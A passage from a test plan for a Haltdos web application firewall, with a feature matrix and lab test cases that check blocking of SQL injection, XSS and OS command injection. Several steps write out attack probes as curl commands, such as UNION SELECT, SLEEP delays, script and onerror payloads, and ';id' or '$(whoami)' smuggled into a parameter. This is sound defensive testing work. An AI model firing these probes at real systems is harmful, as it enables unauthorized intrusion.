| **E3** | Request-rate limiting | C+P+E | V8 | WAF-083 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E4** | Burst limiting | C+P+E | V8 | WAF-083 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E5** | Connection handling (limits, keep-alive, timeouts) | NS | V9 | WAF-084 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E6** | IP-based restrictions | C+P+E | V9 | WAF-085–086 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E7** | Geo-fencing / geo filtering | C+P+E | V9 | WAF-086 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E8** | IP blacklist and whitelist (profile level) | C+P+E | V9 | WAF-085 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E9** | Malicious source protection | C+P+E (Basic/Comp./Adv.) | CMP | WAF-074, WAF-092, WAF-094 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E10** | Threat intelligence integration | C+P+E (custom 3rd party: E) | V9 | WAF-074, WAF-092 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E11** | Request (body) size restrictions | NS | V9 | WAF-088, WAF-113 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E12** | Header size / count restrictions | NS | V9 | WAF-089 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E13** | HTTP method restrictions | NS | V9 | WAF-090 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E14** | IPv4 and IPv6 handling | NS | V9 | WAF-091 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E15** | Traffic anomaly detection (learning error/drop rate) | E | V7 | WAF-095 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E16** | Temporary blacklist and tarpit | NS | V9 | WAF-087 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E17** | Global IP blacklist / whitelist | E | CMP | WAF-093 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **E18** | Dedicated DDoS module (separate product docs) | E / separate | V9 | WAF-096 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## F. API and Web Service Protection

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **F1** | REST API protection | C+P+E | CMP | WAF-097 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F2** | JSON policy validation | P+E | V8 | WAF-019, WAF-098 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F3** | XML policy validation | P+E | V8 | WAF-099 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F4** | API request inspection | C+P+E | CMP | WAF-097 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F5** | API response inspection | E | V8 | WAF-106 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F6** | API HTTP method restrictions | NS | V9 | WAF-090 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F7** | API authentication / token validation (User Groups, bot token) | NS | V9 | WAF-076, WAF-103 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F8** | API rate limiting | C+P+E | V8 | WAF-104 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F9** | WebSocket protection | C+P+E | V9 | WAF-105 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F10** | Malformed JSON handling | P+E | NV | WAF-100 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F11** | Malformed XML handling | P+E | NV | WAF-101 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F12** | Oversized API request handling | NS | V9 | WAF-088 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F13** | API abuse protection | NS | NV | WAF-107 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F14** | Content-type / MIME restrictions | NS | V9 | WAF-102, WAF-112 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **F15** | API discovery / positive model (Swagger upload) | E | V7 | WAF-108 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## G. File Upload and Antivirus

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **G1** | File upload validation | NS | V9 | WAF-109, WAF-116 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G2** | File extension restrictions (Restricted File Upload) | NS | V9 | WAF-109–110 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G3** | MIME-type validation | NS | V9 | WAF-112 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G4** | File size restrictions | NS | V9 | WAF-113 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G5** | Malicious file upload detection | E | V8 | WAF-055, WAF-114 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G6** | Antivirus scanning (internal) | E | V8 | WAF-114–115 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G7** | EICAR test file detection | E | V8 | WAF-114 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G8** | Restricted extension handling (requests for sensitive extensions) | NS | V9 | WAF-109–111 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G9** | Secure file upload policy (end-to-end) | E | KB | WAF-116 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G10** | External antivirus via ICAP | E | V8 | WAF-115 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **G11** | Form-rule file validation (extension / size) | P+E | V9 | WAF-031, WAF-117 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## H. SSL/TLS and Certificate Security

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **H1** | SSL offloading | C+P+E | V9 | WAF-118, WAF-127 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H2** | TLS version restrictions | P+E (upstream) | V9 | WAF-119 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H3** | Weak cipher handling (cipher suite profiles) | C+P+E | V9 | WAF-120 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H4** | Invalid certificate handling | NS | NV | WAF-121 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H5** | Expired certificate handling | NS | NV | WAF-122 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H6** | Client certificate authentication | E | V9 | WAF-123 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H7** | HTTPS redirection | C+P+E | KB | WAF-124 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H8** | HTTP-to-HTTPS enforcement | C+P+E | KB | WAF-124 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H9** | Upstream TLS configuration | P+E | V9 | WAF-125 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H10** | Certificate management | C+P+E | KB | WAF-118, WAF-129 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H11** | HTTPS inspection and decryption | NS | KB | WAF-126 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H12** | OCSP stapling and session caching | NS | V9 | WAF-127 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H13** | Invalid client certificate action | E | V9 | WAF-123 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H14** | Client certificate header forwarding to origin | E | V9 | WAF-123 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **H15** | HTTP/2 support | NS | V9 | WAF-128 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## I. Application Security and Advanced Protection

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **I1** | Positive security model | P+E | V9 | WAF-108, WAF-131 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I2** | Negative security model | C+P+E | V9 | WAF-130 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I3** | Virtual patching / automated patches | E | V9 | WAF-023 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I4** | Machine learning | E | V9 | WAF-026 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I5** | Zero-day detection | E | V9 | WAF-026 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I6** | Website defacement detection | E | V8 | WAF-042 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I7** | Website tampering protection | E | V8 | WAF-038 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I8** | Deception technology | E | V9 | WAF-040 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I9** | Response filtering | E | V8 | WAF-036, WAF-056 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I10** | Sensitive data leakage prevention | E | V9 | WAF-106 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I11** | Custom error pages | P+E | KB | WAF-132 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I12** | Security profile management | NS | V9 | WAF-133 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I13** | Multiple security profiles | P (1 per FQDN) / E (unlimited) | CMP | WAF-133 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I14** | Application-specific policies | NS | V9 | WAF-134 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **I15** | Learning and discovery workflow | E | V7 | WAF-131, WAF-135 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## J. Load Balancing and Availability (application delivery)

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **J1** | Backend health monitoring | C+P+E | V6 | WAF-136 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J2** | Load balancing algorithms | C+P+E (adv: E) | V6 | WAF-137 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J3** | Backend server failover | C+P+E | V6 | WAF-138–139 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J4** | Server groups | C+P+E | V7 | WAF-069, WAF-138 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J5** | Backup servers | C+P+E | KB | WAF-138 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J6** | Health checks (all monitor types) | C+P+E | V6 | WAF-136 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J7** | Session persistence (sticky cookie / hash) | NS | V6 | WAF-140 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J8** | Caching | P+E | V8 | WAF-141 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J9** | Compression | P+E | V6 | WAF-142 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J10** | Upstream connection handling (timeouts, pool, retries) | NS | V9 | WAF-143 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J11** | High availability | E | V9 | WAF-144 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J12** | Maintenance mode / soft down | NS | KB | WAF-050, WAF-139 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **J13** | Configuration sync between nodes | E | KB | WAF-144 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

## K. Monitoring, Logging and Integration

| Ref | Feature | Edition | Doc | Test IDs | Testing Status |
|---|---|---|---|---|---|
| **K1** | Security incident logging | C+P+E | V9 | WAF-145 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K2** | Access logging | C+P+E | V9 | WAF-146 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K3** | Attack event visibility | C+P+E | V9 | WAF-145 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K4** | Security dashboards | C/P limited; E advanced | CMP | WAF-147 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K5** | Reporting | E | CMP | WAF-147 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K6** | Syslog integration | NS | KB | WAF-148 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K7** | SIEM integration | E (docs conflict for C) | CMP | WAF-149 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K8** | SOAR integration | E | CMP | WAF-149 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K9** | API integration | E | V9 | WAF-149 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K10** | Threat intelligence (feeds, custom intel) | C+P+E (custom: E) | V9 | WAF-150 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K11** | Rule execution logs (production / staged rule match) | NS | V9 | WAF-145 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K12** | False-positive identification (FP Finder) | NS | V9 | WAF-151 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K13** | Incident investigation workflow | NS | KB | WAF-151 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K14** | Audit and administrative logging | E | NV | WAF-152 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K15** | Email notification and alarms | E | CMP | WAF-153 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K16** | Webhooks | NS | V9 | WAF-153 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K17** | Log retention and forensics | NS | V9 | WAF-154 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |
| **K18** | Administrator access control (RBAC, 2FA, AAA, identity management) | E | CMP | WAF-152 | [ ] NT [ ] P [ ] F [ ] PP [ ] NA |

# 9. Detailed Test Cases

Expected Results are written in advance. Actual Outcome, Evidence, Testing Status and Remarks are intentionally blank.

## 9.1 Core WAF Protection (Area A)

Attack-class signatures, operational modes, paranoia, CSRF, ML and virtual patching. Always run the baseline first and check the backend log, because a logged event does not prove the request was blocked.

#### WAF-001: Operational Mode: RECORD (documented default)

**Test Case ID:** WAF-001

**Feature:** Operational Mode: RECORD (documented default)

**Edition:** Edition not stated; default per Settings page

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Prove that a request being LOGGED (Record Event) is not the same as being BLOCKED.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Operational Mode = RECORD.

**Test Procedure:**

1. Send a baseline legitimate request (`curl -ski "https://<WAF>/search?q=hello"`). Record status, headers, body hash and response time.
2. Send SQLi probe: `curl -ski "https://<WAF>/search?q=1'%20OR%20'1'='1"`.
3. Confirm the normal application response is returned (no block page).
4. Check the backend access/echo log: did the request reach the origin?
5. In Incidents filter category RECORD and confirm an event exists for the probe.

**Expected Result:**
Request reaches the origin; a RECORD event is generated; no DROP event. Settings page: RECORD captures requests that would have been dropped as Record Events.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-002: Operational Mode: MITIGATION

**Test Case ID:** WAF-002

**Feature:** Operational Mode: MITIGATION

**Edition:** Edition not stated

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Verify that MITIGATION drops matching requests.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Operational Mode = MITIGATION.

**Test Procedure:**

1. Send a baseline legitimate request (`curl -ski "https://<WAF>/search?q=hello"`). Record status, headers, body hash and response time.
2. Repeat the SQLi probe from the previous test.
3. Record the WAF response: status code, body (block page / reference ID), headers.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Request is dropped by the WAF and does not reach the origin; a DROP event is logged. Haltdos Case 9001 describes a 403 block page carrying an incident reference ID: record the real status/body.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-003: Operational Mode: BYPASS

**Test Case ID:** WAF-003

**Feature:** Operational Mode: BYPASS

**Edition:** Edition not stated

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Verify that BYPASS forwards traffic without rule filtering.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Profile Operational Mode = BYPASS.

**Test Procedure:**

1. Send the SQLi probe and an XSS probe (`/search?q=<script>alert(1)</script>`).
2. Check the backend access/echo log: did the request reach the origin?
3. Check Incidents for any DROP/RECORD event for these requests.

**Expected Result:**
Both requests reach the origin unfiltered; no mitigation events are generated for them (Settings page: BYPASS skips all mitigation and rule sets).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-004: SQL Injection: GET parameter (negative + positive)

**Test Case ID:** WAF-004

**Feature:** SQL Injection: GET parameter (negative + positive)

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify detection of classic SQLi in a query-string parameter and that clean input is not blocked.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send a baseline legitimate request (`curl -ski "https://<WAF>/search?q=hello"`). Record status, headers, body hash and response time.
2. Send: `curl -ski "https://<WAF>/search?q=1'%20OR%20'1'='1"`.
3. Send UNION probe: `curl -ski "https://<WAF>/search?q=1%20UNION%20SELECT%20NULL,NULL--"`.
4. Record the WAF response: status code, body (block page / reference ID), headers.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Both malicious requests are dropped (or recorded if mode is RECORD) and logged with a matching SQL Injection rule; the baseline passes; the origin sees only the baseline.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-005: SQL Injection: POST form body and JSON body

**Test Case ID:** WAF-005

**Feature:** SQL Injection: POST form body and JSON body

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify SQLi inspection of urlencoded and JSON bodies.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin has a /login (form) and /api/items (JSON) endpoint.

**Test Procedure:**

1. Baseline: `curl -ski -d "user=alice&pass=x" https://<WAF>/login`.
2. SQLi in form: `curl -ski -d "user=admin'--&pass=x" https://<WAF>/login`.
3. SQLi in JSON: `curl -ski -H "Content-Type: application/json" -d '{"id":"1 OR 1=1"}' https://<WAF>/api/items`.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Both malicious bodies are mitigated and logged; baseline is forwarded.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-006: SQL Injection: payload in headers and cookies

**Test Case ID:** WAF-006

**Feature:** SQL Injection: payload in headers and cookies

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Check that non-parameter inputs (Cookie, User-Agent, Referer, X-Forwarded-For) are inspected.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send `curl -ski -H "Cookie: sid=1' OR '1'='1" https://<WAF>/`.
2. Repeat with `-A "x' OR 1=1--"`, `-H "Referer: http://a/?q=' OR 1=1--"` and `-H "X-Forwarded-For: 1.1.1.1' OR '1'='1"`.
3. Record which locations are blocked and which are only passed.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Expected: injections in inspected locations are mitigated. Any location that passes is recorded as a coverage gap (the docs do not list inspected locations: NOT VERIFIED).

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-007: SQL Injection: time-based / blind variants

**Test Case ID:** WAF-007

**Feature:** SQL Injection: time-based / blind variants

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify that blind SQLi patterns are detected before they can delay the backend.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use a lab DB; payloads are non-destructive delay probes.

**Test Procedure:**

1. Send `?q=1' AND SLEEP(5)--`, `?q=1;WAITFOR DELAY '0:0:5'--`, `?q=1' AND (SELECT 1 FROM pg_sleep(5))--` (URL-encode as needed).
2. Time each request.
3. Check the backend access/echo log: did the request reach the origin?
4. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
Requests are mitigated quickly (no 5 s delay from the origin) and logged. A 5 s response means the payload reached the DB.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-008: LibInjection validation on/off

**Test Case ID:** WAF-008

**Feature:** LibInjection validation on/off

**Edition:** Edition not stated

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Measure the detection effect of 'Enable LibInjection' (default Disable).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Signature-based rules otherwise unchanged.

**Test Procedure:**

1. With LibInjection = Disable send 5 obfuscated SQLi/XSS payloads (case mix, comments, `%0a` whitespace). Record results.
2. Enable LibInjection, save, deploy.
3. Resend the same 5 payloads and the legitimate baseline.
4. Compare incident counts and rule names.

**Expected Result:**
Enabling LibInjection should not reduce detection; any additional detections are logged. Baseline traffic must remain allowed.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-009: Paranoia level comparison

**Test Case ID:** WAF-009

**Feature:** Paranoia level comparison

**Edition:** Edition not stated

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/settings

**Objective:** Observe how LOW, MEDIUM, HIGH and UNDER ATTACK change blocking and false positives.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Prepare 10 attack probes and 10 legitimate but unusual requests.

**Test Procedure:**

1. Set Paranoia = LOW; send the 20 requests; tabulate allowed/blocked.
2. Repeat for MEDIUM, HIGH, UNDER ATTACK.
3. Note the point at which legitimate requests start to be blocked.

**Expected Result:**
Higher levels block equal or more requests; false positives are documented to increase with higher levels. Record per-level results in Remarks.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-010: Reflected XSS: query string and body

**Test Case ID:** WAF-010

**Feature:** Reflected XSS: query string and body

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify detection of reflected XSS payloads.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available.

**Test Procedure:**

1. Send a baseline legitimate request (`curl -ski "https://<WAF>/search?q=hello"`). Record status, headers, body hash and response time.
2. `curl -ski "https://<WAF>/search?q=%3Cscript%3Ealert(1)%3C/script%3E"`.
3. Attribute/event payload: `?q="><img src=x onerror=alert(1)>`.
4. SVG payload: `?q=<svg/onload=alert(1)>`.
5. POST body variant to /search.
6. Record the WAF response: status code, body (block page / reference ID), headers.
7. Check the backend access/echo log: did the request reach the origin?
8. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
All payloads are mitigated and logged under XSS rules; the origin never reflects the payload; baseline passes.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-011: Stored XSS: submit then retrieve

**Test Case ID:** WAF-011

**Feature:** Stored XSS: submit then retrieve

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify that the submission request carrying stored-XSS content is stopped so nothing is stored.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin has a comment form that persists input (e.g. DVWA).

**Test Procedure:**

1. Post benign comment `hello` and confirm it is stored and displayed.
2. Post `<script>alert('stored')</script>` as a comment.
3. Reload the comments page and inspect the HTML.
4. Check the backend access/echo log: did the request reach the origin?
5. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
The malicious submission is mitigated; no script is stored or rendered. NOTE: the WAF only sees requests/responses; if it passes, the app is storing it. Not verified in docs whether stored XSS in responses is inspected.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-012: DOM-based XSS visibility

**Test Case ID:** WAF-012

**Feature:** DOM-based XSS visibility

**Edition:** NOT VERIFIED

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Document what the WAF can and cannot see for DOM XSS (fragments are never sent to the server).

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin page with a DOM sink (e.g. location.hash into innerHTML).

**Test Procedure:**

1. Open `https://<WAF>/dom.html#<img src=x onerror=alert(1)>` in a browser; note whether the script runs.
2. Open the same payload as query string `?x=<img src=x onerror=alert(1)>` where the page reads location.search.
3. Check Incidents for each request.
4. Record in Remarks that fragment-only payloads are invisible to any server-side WAF.

**Expected Result:**
Fragment-only payload is not visible to the WAF (expected; Not Applicable as a WAF control). Query-string variant is detected if the XSS signature matches. Haltdos does not document DOM XSS protection.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-013: OS Command Injection

**Test Case ID:** WAF-013

**Feature:** OS Command Injection

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify detection of shell metacharacters and commands in parameters.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Origin endpoint that does NOT execute input (echo only).

**Test Procedure:**

1. `curl -ski "https://<WAF>/ping?host=127.0.0.1;id"`.
2. `...host=127.0.0.1%7Ccat%20/etc/hostname`.
3. `...host=$(whoami)` (URL-encoded).
4. Windows style: `host=127.0.0.1%26%26whoami`.
5. Check the backend access/echo log: did the request reach the origin?
6. Open Incidents (ADC > Incidents), filter by listener and category (DROP / RECORD); open the event and note rule ID, rule name, action, source IP and timestamp.

**Expected Result:**
All variants are mitigated and logged under command-injection rules; origin never receives them.

**Actual Outcome:**

&nbsp;

&nbsp;

**Evidence / Screenshot:**

&nbsp;

**Testing Status:**

- [ ] Not Tested
- [ ] Pass
- [ ] Fail
- [ ] Partially Pass
- [ ] Not Applicable

**Remarks:**

&nbsp;

---

#### WAF-014: Remote Code Execution commands and expression markers

**Test Case ID:** WAF-014

**Feature:** Remote Code Execution commands and expression markers

**Edition:** C+P+E

**Documentation Reference:** https://docs.haltdos.com/enterprise/waf/listener/profiles/signatures

**Objective:** Verify detection of RCE command strings and well-known inert exploit markers.

**Prerequisites:** Authorized lab only. Listener + origin configured; profile Operational Mode = MITIGATION unless stated; backend access/echo log visible; curl or Burp Suite available. Use inert markers only; origin must not be vulnerable.

